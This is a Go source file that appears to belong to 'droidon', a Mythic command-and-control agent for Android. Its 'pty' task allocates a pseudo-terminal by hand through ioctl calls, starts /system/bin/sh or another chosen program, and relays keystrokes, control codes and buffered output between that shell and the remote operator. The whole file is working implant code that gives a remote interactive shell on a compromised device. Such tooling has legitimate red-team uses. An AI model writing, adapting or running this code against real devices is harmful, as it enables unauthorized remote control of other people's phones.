//go:build linux && (pty || debug)

package pty

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"os/exec"
	"sync/atomic"
	"syscall"
	"time"
	"unsafe"

	"github.com/MythicAgents/droidon/Payload_Type/droidon/droidon/agent_code/pkg/tasks/taskRegistrar"
	"github.com/MythicAgents/droidon/Payload_Type/droidon/droidon/agent_code/pkg/utils/enums/InteractiveTask"

	"github.com/MythicAgents/droidon/Payload_Type/droidon/droidon/agent_code/pkg/utils/structs"
)

func init() {
	taskRegistrar.Register("pty", Run)
}

// ioctl constants from asm-generic/ioctls.h; identical on every Linux arch.
const (
	tiocgptn   = 0x80045430 // get the pty number of the master
	tiocsptlck = 0x40045431 // unlock the pty
	tiocswinsz = 0x5414     // set window size
)

type winsize struct {
	Row, Col, Xpixel, Ypixel uint16
}

func ioctl(fd, request, arg uintptr) error {
	if _, _, errno := syscall.Syscall(syscall.SYS_IOCTL, fd, request, arg); errno != 0 {
		return errno
	}
	return nil
}

// openPTY allocates a pty pair without any third-party package: open /dev/ptmx, unlock it, ask for the
// slave number, then open /dev/pts/<n>.
func openPTY() (*os.File, *os.File, error) {
	master, err := os.OpenFile("/dev/ptmx", os.O_RDWR|syscall.O_NOCTTY, 0)
	if err != nil {
		return nil, nil, fmt.Errorf("open /dev/ptmx: %w", err)
	}
	var unlock int32
	if err = ioctl(master.Fd(), tiocsptlck, uintptr(unsafe.Pointer(&unlock))); err != nil {
		_ = master.Close()
		return nil, nil, fmt.Errorf("unlockpt: %w", err)
	}
	var ptyNumber uint32
	if err = ioctl(master.Fd(), tiocgptn, uintptr(unsafe.Pointer(&ptyNumber))); err != nil {
		_ = master.Close()
		return nil, nil, fmt.Errorf("ptsname: %w", err)
	}
	slave, err := os.OpenFile(fmt.Sprintf("/dev/pts/%d", ptyNumber), os.O_RDWR|syscall.O_NOCTTY, 0)
	if err != nil {
		_ = master.Close()
		return nil, nil, fmt.Errorf("open /dev/pts/%d: %w", ptyNumber, err)
	}
	ws := winsize{Row: 30, Col: 80}
	if err = ioctl(master.Fd(), tiocswinsz, uintptr(unsafe.Pointer(&ws))); err != nil {
		// a wrong size is not fatal, the program just starts with the default terminal size
		_ = err
	}
	return master, slave, nil
}

// startWithPTY runs command with the pty slave as its controlling terminal and returns the master end.
func startWithPTY(command *exec.Cmd) (*os.File, error) {
	master, slave, err := openPTY()
	if err != nil {
		return nil, err
	}
	defer func() { _ = slave.Close() }()
	command.Stdin = slave
	command.Stdout = slave
	command.Stderr = slave
	command.SysProcAttr = &syscall.SysProcAttr{
		Setsid:  true, // required to get job control
		Setctty: true,
		Ctty:    0,
	}
	if err = command.Start(); err != nil {
		_ = master.Close()
		return nil, err
	}
	return master, nil
}

type Arguments struct {
	ProgramPath string
}

func (e *Arguments) UnmarshalJSON(data []byte) error {
	alias := map[string]interface{}{}
	if err := json.Unmarshal(data, &alias); err != nil {
		return err
	}
	if v, ok := alias["program_path"]; ok {
		e.ProgramPath = v.(string)
	}
	return nil
}

// Run opens an interactive pty and bridges it to Mythic's interactive task channel.
func Run(task structs.Task) {
	msg := task.NewResponse()
	args := Arguments{}
	if task.Params != "" {
		if err := json.Unmarshal([]byte(task.Params), &args); err != nil {
			msg.SetError(err.Error())
			task.Job.SendResponses <- msg
			return
		}
	}
	shellBin := args.ProgramPath
	if shellBin == "" {
		shellBin = "/system/bin/sh"
	}
	if _, err := os.Stat(shellBin); err != nil {
		msg.SetError(err.Error())
		task.Job.SendResponses <- msg
		return
	}
	command := exec.Command(shellBin)
	command.Env = append(os.Environ(), "TERM=xterm-256color", "PATH=/system/bin:/system/xbin:/vendor/bin:/product/bin")
	outputChannel := make(chan string, 1)
	errorChannel := make(chan string, 1)

	ptyHandle, err := startWithPTY(command)
	if err != nil {
		msg.SetError(err.Error())
		task.Job.SendResponses <- msg
		return
	}
	defer func() { _ = ptyHandle.Close() }()

	// exitRequested flips when Mythic asks us to close the session, so we can report a clean finish
	// instead of surfacing the killed process as an error.
	var exitRequested int32

	doneChannel := make(chan bool, 2)
	doneTimeDelayChannel := make(chan bool)
	sendTimeDelayChannel := make(chan bool)

	// stdin: Mythic interactive input -> pty
	go func() {
		for {
			inputMsg := <-task.Job.InteractiveTaskInputChannel
			data, err := base64.StdEncoding.DecodeString(inputMsg.Data)
			if err != nil {
				task.Job.InteractiveTaskOutputChannel <- structs.InteractiveTaskMessage{
					TaskUUID:    task.TaskID,
					Data:        base64.StdEncoding.EncodeToString([]byte(err.Error())),
					MessageType: InteractiveTask.Error,
				}
				continue
			}
			var controlByte byte
			switch inputMsg.MessageType {
			case InteractiveTask.Input:
			case InteractiveTask.CtrlA:
				controlByte = 0x01
			case InteractiveTask.CtrlB:
				controlByte = 0x02
			case InteractiveTask.CtrlC:
				controlByte = 0x03
			case InteractiveTask.CtrlD:
				controlByte = 0x04
			case InteractiveTask.CtrlE:
				controlByte = 0x05
			case InteractiveTask.CtrlF:
				controlByte = 0x06
			case InteractiveTask.CtrlG:
				controlByte = 0x07
			case InteractiveTask.Backspace:
				controlByte = 0x08
			case InteractiveTask.Tab:
				controlByte = 0x09
			case InteractiveTask.CtrlK:
				controlByte = 0x0B
			case InteractiveTask.CtrlL:
				controlByte = 0x0C
			case InteractiveTask.CtrlN:
				controlByte = 0x0E
			case InteractiveTask.CtrlP:
				controlByte = 0x10
			case InteractiveTask.CtrlQ:
				controlByte = 0x11
			case InteractiveTask.CtrlR:
				controlByte = 0x12
			case InteractiveTask.CtrlS:
				controlByte = 0x13
			case InteractiveTask.CtrlU:
				controlByte = 0x15
			case InteractiveTask.CtrlW:
				controlByte = 0x17
			case InteractiveTask.CtrlY:
				controlByte = 0x19
			case InteractiveTask.CtrlZ:
				controlByte = 0x1A
			case InteractiveTask.Escape:
				controlByte = 0x1B
			case InteractiveTask.Exit:
				atomic.StoreInt32(&exitRequested, 1)
				_ = ptyHandle.Close()
				if command.Process != nil {
					_ = command.Process.Kill()
				}
				doneChannel <- true
				return
			default:
				task.Job.InteractiveTaskOutputChannel <- structs.InteractiveTaskMessage{
					TaskUUID:    task.TaskID,
					Data:        base64.StdEncoding.EncodeToString([]byte("Unknown control code")),
					MessageType: InteractiveTask.Error,
				}
				continue
			}
			// control codes go first, then whatever text came with them (tab/escape carry a payload)
			if controlByte != 0 {
				if _, err = ptyHandle.Write([]byte{controlByte}); err != nil {
					task.Job.InteractiveTaskOutputChannel <- structs.InteractiveTaskMessage{
						TaskUUID:    task.TaskID,
						Data:        base64.StdEncoding.EncodeToString([]byte(err.Error())),
						MessageType: InteractiveTask.Error,
					}
					continue
				}
			}
			if len(data) > 0 {
				if _, err = io.Copy(ptyHandle, bytes.NewReader(data)); err != nil {
					task.Job.InteractiveTaskOutputChannel <- structs.InteractiveTaskMessage{
						TaskUUID:    task.TaskID,
						Data:        base64.StdEncoding.EncodeToString([]byte(err.Error())),
						MessageType: InteractiveTask.Error,
					}
				}
			}
		}
	}()

	// output: buffer pty output and flush it to Mythic at most once a second
	go func() {
		bufferedOutput := ""
		bufferedError := ""
		for {
			select {
			case <-doneChannel:
				if bufferedOutput != "" {
					task.Job.InteractiveTaskOutputChannel <- structs.InteractiveTaskMessage{
						TaskUUID:    task.TaskID,
						Data:        base64.StdEncoding.EncodeToString([]byte(bufferedOutput)),
						MessageType: InteractiveTask.Output,
					}
				}
				if bufferedError != "" {
					task.Job.InteractiveTaskOutputChannel <- structs.InteractiveTaskMessage{
						TaskUUID:    task.TaskID,
						Data:        base64.StdEncoding.EncodeToString([]byte(bufferedError)),
						MessageType: InteractiveTask.Error,
					}
				}
				return
			case newBufferedOutput := <-outputChannel:
				bufferedOutput += newBufferedOutput
			case newBufferedError := <-errorChannel:
				bufferedError += newBufferedError
			case <-sendTimeDelayChannel:
				if bufferedOutput != "" {
					task.Job.InteractiveTaskOutputChannel <- structs.InteractiveTaskMessage{
						TaskUUID:    task.TaskID,
						Data:        base64.StdEncoding.EncodeToString([]byte(bufferedOutput)),
						MessageType: InteractiveTask.Output,
					}
					bufferedOutput = ""
				}
				if bufferedError != "" {
					task.Job.InteractiveTaskOutputChannel <- structs.InteractiveTaskMessage{
						TaskUUID:    task.TaskID,
						Data:        base64.StdEncoding.EncodeToString([]byte(bufferedError)),
						MessageType: InteractiveTask.Error,
					}
					bufferedError = ""
				}
				if task.Job.Stop != nil && *task.Job.Stop == 1 {
					_ = ptyHandle.Close()
					if command.Process != nil {
						_ = command.Process.Kill()
					}
					return
				}
			}
		}
	}()

	go func() {
		for {
			select {
			case <-doneTimeDelayChannel:
				return
			case <-time.After(1 * time.Second):
				sendTimeDelayChannel <- true
			}
		}
	}()

	// reader: pty master -> output buffer
	go func() {
		reader := bufio.NewReader(ptyHandle)
		buff := make([]byte, 1024)
		for {
			totalRead, readError := reader.Read(buff)
			if readError != nil {
				return
			}
			outputChannel <- string(buff[:totalRead])
		}
	}()

	if err = command.Wait(); err != nil && atomic.LoadInt32(&exitRequested) == 0 {
		msg.SetError(err.Error())
		msg.Completed = true
		task.Job.SendResponses <- msg
	} else {
		outputMsg := task.NewResponse()
		outputMsg.Completed = true
		task.Job.SendResponses <- outputMsg
	}
	doneTimeDelayChannel <- true
	doneChannel <- true
}
